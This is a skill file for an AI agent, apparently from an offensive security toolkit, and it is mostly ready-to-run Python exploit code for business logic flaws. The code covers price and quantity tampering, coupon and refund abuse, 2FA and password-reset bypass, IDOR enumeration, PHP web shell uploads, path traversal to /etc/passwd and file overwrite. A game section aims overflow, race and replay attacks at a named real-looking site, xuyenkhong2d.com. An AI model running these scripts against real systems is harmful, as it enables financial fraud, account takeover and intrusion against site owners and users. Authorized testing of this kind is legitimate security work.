---
name: business-logic
description: "Invoke this skill for application-specific logic flaws that generic scanners miss: price manipulation, race conditions, workflow bypass, privilege escalation via function chaining, game economy exploits, IDOR in business flows, integer overflow in quantities/currency."
---

# business-logic: application logic vulnerability testing

## Why tools miss these

Nuclei, sqlmap, dalfox scan for known patterns. Business logic flaws are unique to each app:
- Negative quantities → free items or money generation
- Race conditions → double-spend, duplicate rewards
- Workflow skip → checkout without payment, MFA without auth
- State machine abuse → invalid transitions (e.g., "refunded" → "shipped")
- Chained IDOR → escalate via multiple API calls

## Decision tree by app type

```
E-commerce / payment    → Section A (price/quantity manipulation)
Gaming / points system  → Section B (economy exploits)
Workflow / multi-step   → Section C (step bypass)
API / multi-tenant      → Section D (cross-tenant data access)
File / content system   → Section E (file logic bypass)
```

## A. E-commerce / payment logic

```python
import requests, json
session = requests.Session()
BASE = "https://TARGET"

# 1. Negative quantity → credit generation
r = session.post(f"{BASE}/cart/add", json={"product_id": 1, "qty": -100})
r2 = session.get(f"{BASE}/cart")
print("Cart after negative qty:", r2.json().get('total'))

# 2. Price parameter tampering (if price in POST body)
r = session.post(f"{BASE}/checkout", json={
    "items": [{"id": 1, "price": 0.01, "qty": 1}],
    "total": 0.01
})
print("Checkout with tampered price:", r.status_code, r.text[:100])

# 3. Currency confusion (mix USD/VND/points)
for currency in ["USD", "VND", "POINTS", "GOLD", "JPY"]:
    r = session.post(f"{BASE}/purchase", json={"amount": 1, "currency": currency})
    print(f"{currency}: {r.status_code} {r.text[:50]}")

# 4. Coupon stacking / reuse
COUPON = "DISCOUNT50"
for i in range(5):
    r = session.post(f"{BASE}/apply-coupon", json={"code": COUPON})
    print(f"Apply #{i+1}: {r.status_code} {r.text[:50]}")

# 5. Refund without return
ORDER_ID = "ORDER_123"
r = session.post(f"{BASE}/refund", json={"order_id": ORDER_ID, "reason": "not_received"})
print("Refund:", r.status_code, r.text[:50])
# Then try to also "receive" the item
r2 = session.post(f"{BASE}/confirm-received", json={"order_id": ORDER_ID})
print("Confirm received after refund:", r2.status_code)
```

## B. Game economy exploits (key for xuyenkhong2d.com)

```python
import requests, asyncio, ssl, websockets, json, time

# --- For protobuf-based game like xuyenkhong2d.com ---

def proto_varint(f, n):
    def ev(n):
        b = []
        while True:
            x = n & 0x7F; n >>= 7
            if n: b.append(x | 0x80)
            else: b.append(x); break
        return bytes(b)
    return ev((f << 3) | 0) + ev(n)

def proto_str(f, s):
    s = s.encode() if isinstance(s, str) else s
    def ev(n):
        b = []
        while True:
            x = n & 0x7F; n >>= 7
            if n: b.append(x | 0x80)
            else: b.append(x); break
        return bytes(b)
    return ev((f << 3) | 2) + ev(len(s)) + s

async def test_game_logic(ws_uri, token="tt.online.guest"):
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ssl_ctx.check_hostname = False
    ssl_ctx.verify_mode = ssl.CERT_NONE
    
    async with websockets.connect(ws_uri, ssl=ssl_ctx,
                                   additional_headers={"Origin": "null"}) as ws:
        
        # 1. Integer overflow in resource amounts
        for amount in [2**31, 2**32, 2**63, -1, 2**31-1, 0xFFFFFFFF]:
            msg = proto_varint(1, 10) + proto_varint(2, amount)  # opcode 10 = buy/spend
            await ws.send(msg)
            try:
                resp = await asyncio.wait_for(ws.recv(), 2)
                print(f"Amount {amount}: {resp.hex()[:30] if isinstance(resp, bytes) else resp[:60]}")
            except: pass
        
        # 2. Race condition: double-spend (send same purchase request simultaneously)
        async def race_purchase():
            buy_msg = proto_varint(1, 10) + proto_str(2, "item_gold") + proto_varint(3, 100)
            tasks = [ws.send(buy_msg) for _ in range(10)]
            await asyncio.gather(*tasks)
            resp = await asyncio.wait_for(ws.recv(), 3)
            return resp
        
        print("[*] Race condition test:")
        try: print(await race_purchase())
        except Exception as e: print(f"Race: {e}")
        
        # 3. Replay attack: resend a successful action message
        # Capture a "success" response, replay the request
        success_msg = b"CAPTURED_SUCCESSFUL_MSG_HEX"
        for i in range(3):
            await ws.send(success_msg)
            try:
                resp = await asyncio.wait_for(ws.recv(), 2)
                print(f"Replay #{i+1}: {resp[:60]}")
            except: pass
        
        # 4. State skip: try endgame actions without prerequisites  
        end_conditions = [
            proto_varint(1, 50) + proto_str(2, "claim_reward"),   # claim without winning
            proto_varint(1, 51) + proto_str(2, "level_complete"), # skip level
            proto_varint(1, 52) + proto_str(2, "unlock_premium"), # unlock without paying
        ]
        for msg in end_conditions:
            await ws.send(msg)
            try:
                resp = await asyncio.wait_for(ws.recv(), 2)
                print(f"State skip: {resp[:60]}")
            except: pass

# asyncio.run(test_game_logic("wss://ws.xuyenkhong2d.com:8443/ws"))
```

## C. Workflow bypass (multi-step process)

```python
import requests

session = requests.Session()
BASE = "https://TARGET"

# Map the workflow: step 1 → step 2 → step 3
workflow = {
    "step1": f"{BASE}/signup",
    "step2": f"{BASE}/verify-email",
    "step3": f"{BASE}/complete-profile",
    "final": f"{BASE}/dashboard",
}

# Try accessing step 3 directly without step 1/2
r = session.get(workflow['final'])
print(f"Skip to final: {r.status_code}")

# Try step 3 with only step 1 completed
session.post(workflow['step1'], json={"email": "test@test.com", "password": "Test123!"})
r = session.get(workflow['final'])  # skip email verify
print(f"Skip email verify: {r.status_code}")

# Password reset without token
r = session.post(f"{BASE}/reset-password", json={"new_password": "Hacked123!", "email": "victim@target.com"})
print(f"Reset without token: {r.status_code} {r.text[:50]}")

# 2FA skip: access post-2FA page during 2FA step
r_pre = session.post(f"{BASE}/login", json={"email": "user@target.com", "password": "pass123"})
# Session is in "awaiting 2FA" state
r_skip = session.get(f"{BASE}/dashboard")  # try to skip 2FA
print(f"2FA skip: {r_skip.status_code}")
```

## D. Cross-tenant IDOR chains

```python
import requests

# User A session (attacker)
sess_a = requests.Session()
# User B session (victim)
sess_b = requests.Session()

BASE = "https://TARGET"

# 1. Enumerate IDs belonging to other tenants
# Find your own objects
my_resp = sess_a.get(f"{BASE}/api/documents")
my_ids = [d['id'] for d in my_resp.json().get('items', [])]
print(f"My document IDs: {my_ids}")

# Guess nearby IDs (sequential IDs = IDOR risk)
if my_ids:
    base_id = my_ids[0]
    for i in range(base_id - 10, base_id + 100):
        r = sess_a.get(f"{BASE}/api/documents/{i}")
        if r.status_code == 200 and i not in my_ids:
            print(f"[!!!] IDOR: accessed document {i} (not mine!)")
            print(f"      Owner: {r.json().get('owner', 'unknown')}")

# 2. Horizontal privilege escalation (same role, different user)
# Access user B's profile as user A
victim_id = "VICTIM_USER_ID"
r = sess_a.get(f"{BASE}/api/users/{victim_id}/profile")
print(f"Access victim profile: {r.status_code}")

# 3. Parameter pollution to change ownership
r = sess_a.post(f"{BASE}/api/documents",
    json={"title": "Test", "owner_id": victim_id})  # try to create as victim
print(f"Create as victim: {r.status_code}")
```

## E. File logic bypass

```python
import requests

session = requests.Session()
BASE = "https://TARGET"

# 1. Upload extension bypass
import io
payloads = [
    ("shell.php", b"<?php system($_GET['c']); ?>", "image/jpeg"),
    ("shell.php.jpg", b"<?php system($_GET['c']); ?>\xff\xd8\xff", "image/jpeg"),
    ("shell.phtml", b"<?php system($_GET['c']); ?>", "image/gif"),
    ("shell.php5", b"<?php system($_GET['c']); ?>", "application/octet-stream"),
    ("shell%00.jpg", b"<?php system($_GET['c']); ?>", "image/jpeg"),
]
for filename, content, ctype in payloads:
    r = session.post(f"{BASE}/upload",
        files={"file": (filename, io.BytesIO(content), ctype)})
    print(f"{filename}: {r.status_code} {r.text[:60]}")

# 2. Path traversal in download
for path in ["../../etc/passwd", "..%2F..%2Fetc%2Fpasswd", "....//....//etc//passwd"]:
    r = session.get(f"{BASE}/download?file={path}")
    if "root:" in r.text: print(f"[!!!] LFI: {path}")

# 3. File overwrite (upload to existing path)
r = session.post(f"{BASE}/upload",
    json={"path": "/var/www/index.php"},
    files={"file": ("index.php", b"<?php phpinfo(); ?>", "application/octet-stream")})
print(f"Overwrite index.php: {r.status_code}")
```

## Record business logic findings

After finding a logic flaw:
```
BUSINESS LOGIC FLAW — [app type]
=================================
Finding: [description]
Steps:
1. [specific API call with exact request]
2. [result showing impact]

Impact: [financial loss / unauthorized access / data manipulation]
Proof: [response showing success]
Severity: usually HIGH-CRITICAL (financial/data impact)

MITRE: T1562 (Impair Defenses) or T1190 (Exploit Public-Facing App)
CWE: CWE-840 (Business Logic Errors)
```
